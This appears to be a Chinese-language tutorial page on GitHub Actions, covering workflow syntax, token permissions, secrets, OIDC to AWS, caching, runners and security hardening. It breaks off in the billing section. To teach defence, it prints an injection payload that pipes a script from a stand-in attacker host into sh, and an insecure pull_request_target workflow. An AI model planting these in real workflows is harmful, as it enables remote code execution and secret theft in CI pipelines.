---
sidebar_position: 1
description: "GitHub Actions 的運作方式，以及我如何安全地使用它：觸發事件、job、matrix、concurrency、environment、GITHUB_TOKEN 權限、secret 與 OIDC 連接 AWS、快取、reusable workflow、runner、安全強化、除錯和收費。"
author: ShigureDD
tags:
  - GitHub Actions
  - GitHub
  - DevOps
  - Security
keywords:
  - github actions tutorial
  - github actions workflow syntax
  - pull_request vs pull_request_target
  - github actions permissions github_token
  - github actions oidc aws
  - github actions reusable workflow vs composite action
  - github actions security hardening
last_update:
  date: 2026/12/26 GMT+8
  author: ShigureDD
---

# GitHub Actions

GitHub Actions 是 GitHub 內置的 CI/CD 系統。放在 `.github/workflows/` 的一個 YAML 檔案描述「當某件事發生時，在某部機器上執行這些指令」。
它很容易上手，也很容易出錯：我見過的事故大多來自權限多於所需的 workflow，或者在有 secret 的情況下執行了 pull request 裏的程式碼。

這一頁講解基本模型、我每星期都會用到的語法，以及我在每個 repository 都會檢查的安全設定。
版本號和限制已在 2026 年 12 月對照 GitHub 文件和各 action 的 repository 核實。

## 基本模型

| 名詞 | 是甚麼 |
| --- | --- |
| Workflow | `.github/workflows/` 裏的一個 YAML 檔案。一個 repository 可以有很多個。 |
| Event | 啟動 workflow 的事件：push、pull request、排程、手動按鈕、另一個 workflow。 |
| Job | 在同一部 runner 上執行的一組 step。除非用 `needs` 串連，否則 job 會並行執行。 |
| Step | 一條 shell 指令（`run`）或一個 action（`uses`）。同一個 job 的 step 共用同一個檔案系統。 |
| Runner | 執行 job 的機器：GitHub-hosted 或 self-hosted。GitHub-hosted runner 每個 job 都是全新的。 |
| Action | 可重用的 step 單元，例如 `actions/checkout`。可以是 JavaScript、Docker 或 composite。 |

```mermaid
flowchart LR
  E["Event: push or pull_request"] --> W["Workflow: .github/workflows/ci.yml"]
  W --> J1["Job: lint"]
  W --> J2["Job: test (matrix)"]
  J1 --> J3["Job: deploy (needs: lint, test)"]
  J2 --> J3
  subgraph R["Runner: ubuntu-latest (fresh VM per job)"]
    S1["Step: actions/checkout"] --> S2["Step: npm ci"] --> S3["Step: npm test"]
  end
  J2 -.-> R
```

這個模型帶來兩個結果。Job 之間不共用檔案，所以一個 job 建置出來的東西必須以 artifact 傳遞，或者重新建置。
另外每個 job 都有自己的 `GITHUB_TOKEN`，所以每個 job 的權限可以不同。

## 觸發事件

`on` 列出觸發的事件。以下接近我在應用程式 repository 裏用的設定：

```yaml
on:
  push:
    branches: [main, 'release/**']
    paths-ignore: ['docs/**', '**.md']
  pull_request:
    branches: [main]
    paths: ['src/**', 'package-lock.json', '.github/workflows/ci.yml']
  workflow_dispatch:
    inputs:
      environment:
        type: environment
        required: true
      dry-run:
        type: boolean
        default: true
  schedule:
    - cron: '30 1 * * 1'
      timezone: "Asia/Hong_Kong"
  release:
    types: [published]
```

### push 和 pull_request

- `branches`、`branches-ignore`、`tags`、`paths` 和 `paths-ignore` 用來篩選事件。同一個事件不可以同時用
  `paths` 和 `paths-ignore`；改為在 `paths` 裏用 `!` pattern。
- 對 `pull_request` 而言，`branches` 比對的是 **base** branch（合併目標），不是 PR 的 branch。
- 陷阱：如果 workflow 因為 path 或 branch 篩選而被略過，它產生的 required status check 會一直停在「Pending」，令 PR 無法合併。
  要麼讓這個 check 每次都執行，要麼加一個永遠回報成功的小 job。Required check 的設定見 [Pull Requests](/docs/git/github/pull-requests)。

### workflow_dispatch

加入「Run workflow」按鈕，也讓 `gh workflow run` 可以啟動 workflow。最多可定義 25 個 input（payload 上限 65,535 個字元）。
Input 類型有 `boolean`、`number`、`string`、`choice` 和 `environment`。在 `inputs` context 裏，`boolean` input 是真正的 Boolean，其他都是字串。

### schedule

- Cron 使用 POSIX 語法，預設以 **UTC** 執行。可以加上 `timezone` key 並填入 IANA 時區名稱，如上例。
  遇上夏令時間向前跳的時段，執行會順延到下一個有效時間。
- 最短間隔是每 5 分鐘。
- 繁忙時段（特別是整點）經常延遲，排隊中的執行也可能被丟棄。我會排在 `17` 或 `43` 這類不整齊的分鐘。
- 排程 workflow 只會從 default branch 執行。
- Public repository 如果 60 日沒有任何活動，排程 workflow 會被自動停用。Fork 預設停用排程。

### workflow_run

在另一個 workflow 被請求或完成後執行，例如「CI 成功後才部署」。
`workflow_run` workflow 檔案必須在 default branch 上，而且最多只可串連三層。

```yaml
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
    branches: [main]

jobs:
  notify:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    steps:
      - run: echo "CI passed on main"
```

即使觸發它的 CI 來自 fork，`workflow_run` 仍然擁有 secret 和可寫入的 token，所以絕對不要下載並執行觸發 run 的 artifact。

### release

Activity type 有 `published`、`unpublished`、`created`、`edited`、`deleted`、`prereleased` 和 `released`。
Draft release 不會觸發 `created`、`edited` 或 `deleted`。我用 `published`，因為正式版和 pre-release 都會觸發。
我如何發佈 release 見 [Releases](/docs/git/github/releases)。

### pull_request 與 pull_request_target {#pull-request-vs-pull-request-target}

| | `pull_request` | `pull_request_target` |
| --- | --- | --- |
| Workflow 檔案來源 | PR 的 merge commit | Base repository 的 default branch |
| 預設 checkout | PR 的 merge commit | Base branch（不是 PR 的程式碼） |
| Fork PR 的 secret | 沒有，只有唯讀的 `GITHUB_TOKEN` | Repository 和 organization secret |
| Fork PR 的 `GITHUB_TOKEN` | 唯讀 | 可以讀寫 |
| 能否安全處理不受信任的程式碼 | 可以 | 只有在從不執行 PR 程式碼時才安全 |

`pull_request_target` 是為了替 fork PR 加 label 或留 comment 這類需要可寫 token 的工作而設。
危險在於「pwn request」：workflow checkout PR head，然後執行裏面的任何東西（`npm install`、`make test`、建置 script）。
這些程式碼由攻擊者控制，而現在它們帶着你的 secret 和可寫 token 執行。

```yaml
# INSECURE: do not copy
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test
```

GitHub 加了兩道防護，但我不會依賴它們：

- `actions/checkout` v7 在 `pull_request_target` 和 `workflow_run` 下拒絕 checkout fork PR 的程式碼，除非設定
  `allow-unsafe-pr-checkout: true`。用 `git fetch` 或 `gh pr checkout` 取得程式碼則會繞過這個檢查。
- 一條預設的 Actions policy 會在 public repository 封鎖 `pull_request_target` 事件。它不適用於 private 或 internal repository。

我的規則：凡是建置或測試 PR 程式碼的，一律用 `pull_request`。如果 fork PR 需要有權限的後續動作（留 comment、加 label），
就放在另一個從不執行 PR 程式碼的 workflow。

## Job

### needs、if 和 outputs

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.meta.outputs.tag }}
    steps:
      - id: meta
        run: echo "tag=v$(date +%Y%m%d)-${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"

  build:
    needs: version
    if: github.event_name != 'schedule'
    runs-on: ubuntu-latest
    steps:
      - env:
          TAG: ${{ needs.version.outputs.tag }}
        run: echo "Building $TAG"

  report:
    needs: [version, build]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: echo "build result was ${{ needs.build.result }}"
```

- `needs` 令 job 等待。如果所依賴的 job 失敗或被略過，依賴它的 job 也會被略過，除非它的 `if` 用了
  `always()`、`failure()` 或 `!cancelled()` 這類狀態函數。
- 在 `if` 裏可以省略 expression 的外殼，除非 expression 以 `!` 開頭。
- Job output 必須來自 step output，而且是字串。

### Matrix

```yaml
jobs:
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [22, 24]
        include:
          - os: ubuntu-latest
            node: 24
            coverage: true
        exclude:
          - os: windows-latest
            node: 22
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test
      - if: matrix.coverage
        run: npm run coverage
```

- `exclude` 移除組合。`include` 會為符合的組合加入 key，或者加入新的組合。
- `fail-fast` 預設是 `true`：一個失敗就取消其餘的。測試 matrix 我會關掉它，這樣可以看到每一個失敗的組合。
- `max-parallel` 限制同時執行的 matrix job 數目，測試共用某個資源時很有用。
- 每次 workflow run 的 matrix 最多產生 256 個 job。

### Concurrency 和 timeout

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
```

- 一個 concurrency group 容許一個執行中和一個等候中的 run。較新的等候中 run 會取代較舊的那個。
  `cancel-in-progress: true` 連執行中的也會取消。
- PR 我會取消執行中的（只有最新 commit 才重要），部署則永不取消，因為部署做到一半比排隊更糟。
- 文件亦描述了 `queue` 選項（`single` 或 `max`，`max` 容許最多 100 個等候中的 run），它不可以與 `cancel-in-progress` 一起使用。我還未用過。
- Job 的 `timeout-minutes` 預設是 360。請調低它。卡住的測試應該在 15 分鐘內失敗，而不是燒掉六小時的 runner 時間。Step 也接受 `timeout-minutes`。

### Environment 和部署保護

設定了 `environment: production` 的 job 必須先通過該 environment 的保護規則才會開始，通過後才會取得該 environment 的 secret 和 variable。

- **Required reviewers**：最多六個用戶或 team。一個批准就足夠。也可以禁止自我審批，令觸發部署的人不能批准它。
- **Wait timer**：1 至 43,200 分鐘（30 日）。等候時間不收費。
- **Deployment branches and tags**：限制哪些 ref 可以部署，例如只限 `main` 和 `v*` tag。
- **Custom deployment protection rules**：由 GitHub App 批准或拒絕部署。

這裏要留意方案限制。在 Free、Pro 和 Team 方案，required reviewers、wait timer 和 custom rule 只在 **public** repository 有效。
Private repository 要用 environment secret，需要 Pro、Team 或 Enterprise。

## Context、expression 和 workflow command

Expression 使用 `${{ <expression> }}` 語法，從 context 讀取資料：

| Context | 例子 |
| --- | --- |
| `github` | `github.ref`、`github.sha`、`github.event_name`、`github.event.pull_request.number` |
| `env`、`vars`、`secrets` | `vars.SITE_BUCKET`、`secrets.NPM_TOKEN` |
| `job`、`steps`、`runner` | `steps.meta.outputs.tag`、`runner.os` |
| `matrix`、`strategy`、`needs`、`inputs` | `matrix.node`、`needs.build.result`、`inputs.dry-run` |

常用函數：`contains`、`startsWith`、`format`、`join`、`toJSON`、`fromJSON`、`hashFiles`，以及狀態函數
`success()`、`failure()`、`always()`、`cancelled()`。

Step 透過寫入特定檔案與 runner 溝通，檔案路徑放在環境變數裏：

```bash
# Step output, read later as steps.<id>.outputs.version
echo "version=1.4.0" >> "$GITHUB_OUTPUT"

# Environment variable for all later steps in this job
echo "DEPLOY_ID=$(uuidgen)" >> "$GITHUB_ENV"

# Markdown shown on the run summary page
echo "### Deployed 1.4.0 to production" >> "$GITHUB_STEP_SUMMARY"

# Multiline value: use a delimiter that cannot appear in the content
delimiter="EOF_$(openssl rand -hex 8)"
{
  echo "notes<<$delimiter"
  cat release-notes.md
  echo "$delimiter"
} >> "$GITHUB_OUTPUT"

# Hide a value that is not a GitHub secret from the logs
echo "::add-mask::$TEMP_PASSWORD"
```

### Script injection {#script-injection}

Expression 會在 shell 執行**之前**展開。如果數值來自用戶，它就會變成你 script 的一部分。
一個標題為 `a"; curl https://evil.example | sh; echo "` 的 PR 會把以下 step 變成遠端執行程式碼：

```yaml
# Vulnerable
- name: Check PR title
  run: |
    title="${{ github.event.pull_request.title }}"
    if [[ "$title" =~ ^feat ]]; then echo "feature"; fi
```

修正方法是經環境變數傳入數值，shell 就會把它當作資料處理：

```yaml
# Safe
- name: Check PR title
  env:
    TITLE: ${{ github.event.pull_request.title }}
  run: |
    if [[ "$TITLE" =~ ^feat ]]; then echo "feature"; fi
```

凡是用戶可以輸入的欄位都要當作不受信任：PR 和 issue 的標題與內文、comment 內文、branch 名稱、commit message、作者名稱和電郵、label。
`actions/github-script` 的輸入也一樣。透過 `env` 或 action input 傳入，永遠不要直接嵌入。

## GITHUB_TOKEN 和權限

每個 job 開始時，GitHub 會建立一個 `GITHUB_TOKEN`：一個限於該 repository 的 GitHub App installation token。
Job 完成時它便失效（在 self-hosted runner 上最長 24 小時）。

**預設權限**在 Settings、Actions、General 的「Workflow permissions」設定：

- **Read and write permissions**（寬鬆）：所有 scope 都可讀寫。
- **Read repository contents and packages permissions**（限制）：只有 `contents` 和 `packages` 可讀。

Organization 或 enterprise 可以強制使用限制設定。我相信較新的 repository 和 organization 預設是限制設定，
但較舊的 repository 往往仍是可讀寫，所以請檢查你的設定（新 repository 目前的預設值並未在本頁核實）。

然後在 workflow 裏覆寫，先在 workflow 層級，再按 job 設定：

```yaml
permissions:
  contents: read

jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - run: gh pr edit "$PR" --add-label ci-checked
        env:
          GH_TOKEN: ${{ github.token }}
          PR: ${{ github.event.pull_request.number }}
          GH_REPO: ${{ github.repository }}
```

- 只要列出任何一項權限，所有未列出的權限都會變成 `none`。這令最小權限變得容易：每個 workflow 都以
  `permissions: contents: read`（或 `permissions: {}`）開始，再按 job 加入所需 scope。
- 在 reusable workflow 裏，巢狀呼叫只能保持或收窄權限，不能提高。
- 同一個設定頁的 **Allow GitHub Actions to create and approve pull requests** 控制 token 能否開啟和批准 PR。
  除非有 bot workflow 需要開 PR，否則我會關掉它，而且永遠不讓 workflow 批准 PR，因為那等於繞過了 required review。
- 由 `GITHUB_TOKEN` 觸發的事件不會建立新的 workflow run（以免形成無限循環），`workflow_dispatch` 和 `repository_dispatch` 除外。
  [GITHUB_TOKEN 概念頁](https://docs.github.com/en/actions/concepts/security/github_token)另載明一種情況：workflow 以 `GITHUB_TOKEN` 建立或更新 PR 時，
  所產生的 `pull_request` 事件（`opened`、`synchronize` 或 `reopened`）會建立處於待批准狀態的 run，須由具備寫入權限的用戶批准後方會執行。
  如需 bot PR 的 CI 無須批准即可開始，請改用 GitHub App installation token 建立 PR。

## Secret、variable 和 OIDC

### Secret 和 variable

| 層級 | 在哪裏設定 | 誰可以讀取 |
| --- | --- | --- |
| Organization | Org 設定 | 你選擇的 repository（按可見度或清單） |
| Repository | Repo 設定 | 該 repository 的所有 workflow |
| Environment | Environment 設定 | 只限引用該 environment、並已通過保護規則的 job |

- Secret（`secrets.NAME`）經加密，並會在 log 中遮蔽。Variable（`vars.NAME`）是純文字，用於 bucket 名稱或 region 這類不敏感的設定。
- 同名 secret 存在於多個層級時，以最低層級為準：environment 優先於 repository，repository 優先於 organization
  （[secrets reference](https://docs.github.com/en/actions/reference/security/secrets)）。
- 遮蔽只是盡力而為。經轉換的 secret（base64、拆開、URL 編碼）可能外洩。不要 echo secret，衍生出來的值用 `::add-mask::` 遮蔽。
- 每個 secret 上限 48 KB。較大的檔案可以加密後 commit，只把密碼存為 secret。
- **由 fork PR 觸發的 workflow 不會取得任何 secret**，只有唯讀的 `GITHUB_TOKEN`。Dependabot PR 亦以同樣方式處理，所以它們改用 Dependabot secret。

### OIDC 連接 AWS

Secret 裏的長期雲端金鑰是我第一樣會移除的東西。使用 OpenID Connect 時，job 向 GitHub 索取一個短期的簽署 token，
再換取臨時雲端憑證。Job 需要 `id-token: write`：

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: aws-actions/configure-aws-credentials@789683517d297d8e6dae7a179e3ab5483a61a739 # v6.3.3
        with:
          role-to-assume: arn:aws:iam::111122223333:role/contoso-web-deploy
          aws-region: ap-east-1
      - run: aws sts get-caller-identity
```

安全性取決於 role 的 trust policy。一定要檢查 `aud`，並盡可能收窄 `sub`：

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:octo-org/contoso-web:environment:production"
        }
      }
    }
  ]
}
```

`sub` 的組成方式：

| Job 情況 | `sub` 例子 |
| --- | --- |
| 引用了 environment | `repo:octo-org/contoso-web:environment:production` |
| 由 pull request 觸發，沒有 environment | `repo:octo-org/contoso-web:pull_request` |
| Branch push，沒有 environment | `repo:octo-org/contoso-web:ref:refs/heads/main` |
| Tag push，沒有 environment | `repo:octo-org/contoso-web:ref:refs/tags/v1.2.0` |

- 我最喜歡收窄到 environment：只有在 environment 的 reviewer 和 branch 規則都通過後，才能 assume 這個 role。
- 部署用的 role 絕對不要用 `repo:octo-org/*` 或沒有限制的 `StringLike` 萬用字元，否則任何 branch，以及某些觸發事件下的任何 PR，都可以 assume 它。
- 2026 年 7 月 15 日之後建立的 repository 使用不可變的 `sub` 格式（[OIDC reference](https://docs.github.com/en/actions/reference/security/oidc)），包含 owner 和 repository 的 ID，例如
  `repo:octo-org@123456/octo-repo@456789:ref:refs/heads/main`。較舊的 repository 除非選擇加入，否則保留舊格式。
  寫 trust policy 前，先從一次測試 run 讀取真實的 claim。

AWS 那邊（identity provider、role 和 Terraform）寫在我的
[IAM](/docs/cloud/aws/security-identity/iam) 和
[Terraform with GitHub Actions to EC2](/docs/cloud/aws/devops/terraform-github-actions-ec2) 筆記中，這裏不再重複。

## 速度：快取和 artifact

**快取**在不同 run 之間重用已下載的依賴。各個 setup action 已內置這功能：

```yaml
- uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
  with:
    node-version-file: .nvmrc
    cache: npm
    cache-dependency-path: app/package-lock.json
```

- `cache` 支援 `npm`、`yarn` 和 `pnpm`。它快取的是套件管理工具的全域快取，不是 `node_modules`，所以 `npm ci` 仍會執行，但不用經網絡下載。
- 目前的 setup-node 版本在 `package.json` 的 `packageManager` 或 `devEngines.packageManager` 欄位指明 npm 時，會自動啟用 npm 快取。
  對有權限的 workflow（release、deploy），README 建議以 `package-manager-cache: false` 關閉，因為被污染的快取是一條攻擊途徑。

其他情況直接用 `actions/cache`：

```yaml
- uses: actions/cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0
  with:
    path: ~/.cache/ms-playwright
    key: playwright-${{ runner.os }}-${{ hashFiles('package-lock.json') }}
    restore-keys: |
      playwright-${{ runner.os }}-
```

- 每個 repository 的快取上限是 10 GB。未使用的項目預設 7 日後移除；付費方案可以設定保留期和大小。
- 快取按 branch 劃分範圍。一個 run 可以還原自己 branch 和 default branch 的快取，PR run 亦可以還原其 base branch 的快取。
  PR run 建立的快取只可以被該 PR 的重新執行還原。
- `pull_request_target` workflow 對 default branch 範圍內的快取僅有唯讀權限，可以還原現有項目，但不能建立或覆寫，
  因而堵住了一條快取污染的途徑（[Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)）。

**Artifact** 在 job 之間傳遞檔案，並在 run 結束後保留建置產物：

```yaml
- uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
  with:
    name: dist
    path: dist/
    retention-days: 7

# In a later job
- uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
  with:
    name: dist
    path: dist
```

Artifact 和 log 預設保留 90 日。Public repository 可設定 1 至 90 日，private repository 可設定 1 至 400 日。
只為部署而存在的建置產物，我會用 `retention-days: 7`，因為 artifact 儲存量會計入方案用量。

## 重用：composite action 和 reusable workflow

**Composite action** 把多個 step 打包，放在一個有 `action.yml` 的資料夾：

```yaml
# .github/actions/setup-project/action.yml
name: Setup project
description: Install Node and dependencies with cache
runs:
  using: composite
  steps:
    - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
      with:
        node-version-file: .nvmrc
        cache: npm
    - run: npm ci
      shell: bash
```

**Reusable workflow** 把整個 job 打包，並宣告 `workflow_call`：

```yaml
# octo-org/shared-workflows/.github/workflows/deploy.yml
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
    secrets:
      SLACK_WEBHOOK:
        required: false

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}
    steps:
      - run: echo "deploying to ${{ inputs.environment }}"
```

```yaml
# Caller
jobs:
  deploy:
    uses: octo-org/shared-workflows/.github/workflows/deploy.yml@v1 # pin a full SHA in real use
    with:
      environment: production
    secrets: inherit
```

| | Composite action | Reusable workflow |
| --- | --- | --- |
| 重用單位 | 你的 job 裏的 step | 整個 job |
| 使用方式 | 在 step 裏寫 `uses:` | 在 job 層級寫 `uses:` |
| 自己的 runner 和 `runs-on` | 沒有，在呼叫者的 job 內執行 | 有，定義自己的 job |
| Environment 和審批 | 不支援 | 支援 |
| Secret | 以 input 傳入 | `secrets:` 對應或 `secrets: inherit` |
| Log | 摺疊成一個 step | 每個 job 和 step 分開顯示 |
| 巢狀 | Composite 內可再用 composite | 最多 10 層，每次 run 最多 50 個不同的 reusable workflow |
| 適合 | 「安裝 Node 和依賴」 | 「我們的標準部署流程」 |

Reusable workflow 的注意事項：

- `secrets: inherit` 會傳遞呼叫者能看到的所有 secret，只適用於同一個 organization 內，或同一個 enterprise 內的不同 organization。
  共用 workflow 我傾向明確列出 secret，令介面一目了然。
- 呼叫者在 workflow 層級設定的 `env` 不會傳到被呼叫的 workflow。請用 input。

## Runner

### GitHub-hosted runner

截至 2026 年 12 月，[runner-images](https://github.com/actions/runner-images) 的 README 列出：

| Label | Image |
| --- | --- |
| `ubuntu-latest` | Ubuntu 26.04（x64） |
| `ubuntu-26.04`、`ubuntu-24.04`、`ubuntu-22.04` | Ubuntu（x64） |
| `ubuntu-26.04-arm`、`ubuntu-24.04-arm`、`ubuntu-22.04-arm` | Ubuntu（arm64） |
| `ubuntu-slim` | 1 vCPU container，job 上限 15 分鐘 |
| `windows-latest` | Windows Server 2025 連 Visual Studio 2026 |
| `windows-11-arm` | Windows 11（arm64） |
| `macos-latest` | macOS 26（arm64） |
| `macos-15`、`macos-26` | macOS（arm64，Apple silicon） |
| `macos-15-intel`、`macos-26-intel` | macOS（x64） |

:::warning
撰寫本文時，docs.github.com 的 runner 參考表仍把 `ubuntu-latest` 對應到 Ubuntu 24.04，而 runner-images README 則寫 26.04。
`-latest` label 會在你的 repository 毫無改動的情況下轉換。如果 job 依賴作業系統套件，請固定使用明確的 label，例如 `ubuntu-24.04`。
:::

- Public repository 的標準 runner 在 Linux 和 Windows 上有 4 vCPU 和 16 GB RAM。Private repository 則是 2 vCPU 和 8 GB。
- Linux 和 macOS runner 的 `sudo` 不需要密碼。
- 一個 job 在 GitHub-hosted runner 上最多執行 6 小時。

### Larger runner

Larger runner（更多 CPU 和 RAM、GPU、固定 IP 範圍、Azure private networking）只供 Team 和 Enterprise Cloud 方案使用。即使是 public repository 也一定收費。

### Self-hosted runner

Self-hosted runner 在你自己的機器上執行：適合需要存取私有網絡、特殊硬件或節省成本的情況。
除非設定為 ephemeral，例如只執行一個 job 便被移除的 just-in-time（JIT）runner，否則它們在 job 之間不會被清空。
一個 job 在 self-hosted runner 上最多可執行 5 日。

**永遠不要把 self-hosted runner 接到 public repository。** 任何人都可以開 fork PR，視乎你的批准設定，那個 PR 的 workflow
會在你的機器上、你的網絡內執行，還可以留下東西給下一個 job。Private repository 請在隔離網絡中使用 ephemeral runner，
並用 runner group 限制只有特定 repository 可以使用。

## 安全強化清單 {#hardening-checklist}

- [ ] 預設 token 權限為限制設定，每個 workflow 都以 `permissions: contents: read` 開始。
- [ ] 第三方 action 固定到**完整長度的 commit SHA**，並附上版本註解。控制 action repository 的人可以移動 tag。
  確認 SHA 來自 action 本身的 repository，而不是 fork。
- [ ] 用 Dependabot 更新 action，令固定的 SHA 不會過時：

  ```yaml
  # .github/dependabot.yml
  version: 2
  updates:
    - package-ecosystem: "github-actions"
      directory: "/"
      schedule:
        interval: "weekly"
  ```

- [ ] 如果後續 step 不需要 push，在 `actions/checkout` 設定 `persist-credentials: false`。由 v6 開始 token 存放在
  `$RUNNER_TEMP` 下的獨立檔案而不是 `.git/config`，但在它存在期間，job 裏任何 step 仍然可以使用它。
- [ ] 沒有任何 `pull_request_target` 或 `workflow_run` workflow 會 checkout 並執行 PR 程式碼。
- [ ] 不受信任的輸入經 `env` 傳入，永遠不直接嵌入 `run`（見 [script injection](#script-injection)）。
- [ ] 雲端存取使用 OIDC 並收窄 `sub`，不用長期金鑰。
- [ ] 部署 job 使用設有 required reviewers 和 branch 規則的 environment。
- [ ] CodeQL code scanning 已啟用 GitHub Actions 分析，可以找出 workflow 中的 injection 和不安全的觸發事件。
- [ ] Repository 有執行 [OpenSSF Scorecard](https://github.com/ossf/scorecard)（透過 `ossf/scorecard-action`，撰寫本文時為 v2.6.0）。
  它的 Dangerous-Workflow 和 Token-Permissions 檢查可以找出上面大部分項目。
- [ ] Self-hosted runner 只用於 private repository，並且是 ephemeral。

GitHub 文件現在也描述了 **workflow dependency lockfile**（`.github/workflows/actions.lock`，由 `gh actions-lock` CLI extension 產生）。
它固定每一個 action，包括間接依賴，GitHub 表示採用它的 repository 可以取代 SHA 固定。我還未採用，所以這裏只是提及。

## 完整例子

每個 PR 都建置和測試，push 到 `main` 時部署到 S3。測試使用唯讀 token；只有部署 job 可以索取 OIDC token，而且必須先通過 `production` environment 的規則。

```yaml
# .github/workflows/ci.yml
name: ci

on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false

      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version-file: .nvmrc
          cache: npm

      - run: npm ci
      - run: npm run lint
      - run: npm test
      - run: npm run build

      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: dist
          path: dist/
          retention-days: 7

  deploy:
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: production
    permissions:
      contents: read
      id-token: write
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
        with:
          name: dist
          path: dist

      - uses: aws-actions/configure-aws-credentials@789683517d297d8e6dae7a179e3ab5483a61a739 # v6.3.3
        with:
          role-to-assume: arn:aws:iam::111122223333:role/contoso-web-deploy
          aws-region: ap-east-1

      - name: Sync to S3
        env:
          BUCKET: ${{ vars.SITE_BUCKET }}
        run: aws s3 sync dist/ "s3://$BUCKET/" --delete

      - name: Summary
        run: echo "Deployed ${GITHUB_SHA::7} to production" >> "$GITHUB_STEP_SUMMARY"
```

為甚麼這樣寫：

- Workflow 層級設定 `permissions: contents: read`；部署 job 只額外加上 `id-token: write`。
- 部署 job 完全不 checkout repository，它部署的正是經過測試的那份 artifact。
- PR 的 run 會互相取消；部署則排隊，永不中途取消。
- `contoso-web-deploy` 的 trust policy 只接受等於 `repo:octo-org/contoso-web:environment:production` 的 `sub`。

## 除錯

**Debug logging。** 把 repository secret 或 variable `ACTIONS_STEP_DEBUG` 設為 `true` 可取得 step debug log，
`ACTIONS_RUNNER_DEBUG` 設為 `true` 可取得 runner 診斷 log。如果 secret 和 variable 都有設定，以 secret 為準。
只需偶爾一次的話，改用「Re-run jobs」並勾選「Enable debug logging」。

**GitHub CLI。** 我很少開網頁介面看 run：

```bash
gh run list --workflow ci.yml --branch main --limit 5
gh run view 1234567890 --log-failed
gh run watch 1234567890 --exit-status
gh run rerun 1234567890 --failed --debug
gh workflow run ci.yml --ref main
gh workflow run deploy.yml -f environment=staging -f dry-run=true
```

一次 workflow run 最多可以重新執行 50 次。

**用 act 在本機執行。** [act](https://github.com/nektos/act)（撰寫本文時為 v0.2.99）讀取你的 workflow，並在 Docker container 中執行 job：

```bash
act -l
act pull_request -j test
act workflow_dispatch -W .github/workflows/deploy.yml --input dry-run=true
```

以我的經驗，它很適合快速檢查 YAML 和 shell step，但它不是 GitHub。預設 image 比 hosted runner image 小得多，沒有 OIDC token，
environment 和審批不會生效，Windows 和 macOS job 不能在 Linux container 中執行，快取等服務的行為也不同。
目前有哪些功能未支援，請查看 act 的使用指南。我用它做內部循環，真正的檢查仍然 push 到 branch。
靜態檢查方面，`actionlint` 和 `zizmor` 可以在 push 之前找出語法錯誤和安全問題。

## 收費基礎

GitHub 已把 Actions 的收費方式，由免費分鐘數加作業系統倍數，改為每月以 **USD 計算的包含運算額度**，按每分鐘費率扣除。

| 方案 | 每月包含運算額度 | Artifact 儲存 | 每個 repository 的快取 |
| --- | --- | --- | --- |
| Free、Free for organizations | USD 12 | 500 MB | 10 GB |
| Pro | USD 18 | 1 GB | 10 GB |
| Team | USD 18 | 2 GB | 10 GB |
| Enterprise Cloud | USD 300 | 50 GB | 10 GB |

| 標準 runner | 每分鐘 USD |
| --- | --- |
| Linux 1-core（`ubuntu-slim`） | 0.002 |
| Linux 2-core x64 | 0.006 |
| Linux 2-core arm64 | 0.005 |
| Windows 2-core x64 或 arm64 | 0.010 |
| macOS | 0.062 |

- **Public repository 使用標準 GitHub-hosted runner 免費**，不會扣除包含額度。Larger runner 即使在 public repository 也收費。
- 目前 GitHub 不會就 self-hosted runner 按分鐘收費（機器成本由你負責）。GitHub 曾於 2025 年 12 月 16 日宣布，
